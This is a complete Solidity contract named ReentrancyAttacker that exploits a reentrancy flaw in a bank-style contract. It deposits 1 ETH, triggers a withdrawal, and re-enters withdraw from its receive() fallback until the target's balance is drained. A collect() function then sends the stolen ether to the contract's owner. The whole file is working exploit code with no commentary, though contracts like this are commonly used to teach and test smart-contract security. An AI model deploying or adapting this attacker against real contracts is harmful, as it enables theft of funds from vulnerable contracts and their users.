// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableBank {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract ReentrancyAttacker {
    IVulnerableBank public immutable bank;
    address public owner;
    uint256 public constant AMOUNT = 1 ether;

    constructor(address _bank) {
        bank = IVulnerableBank(_bank);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value >= AMOUNT, "Need at least 1 ETH");
        bank.deposit{value: AMOUNT}();
        bank.withdraw(AMOUNT);
    }

    receive() external payable {
        if (address(bank).balance >= AMOUNT) {
            bank.withdraw(AMOUNT);
        }
    }

    function collect() external {
        payable(owner).transfer(address(this).balance);
    }
}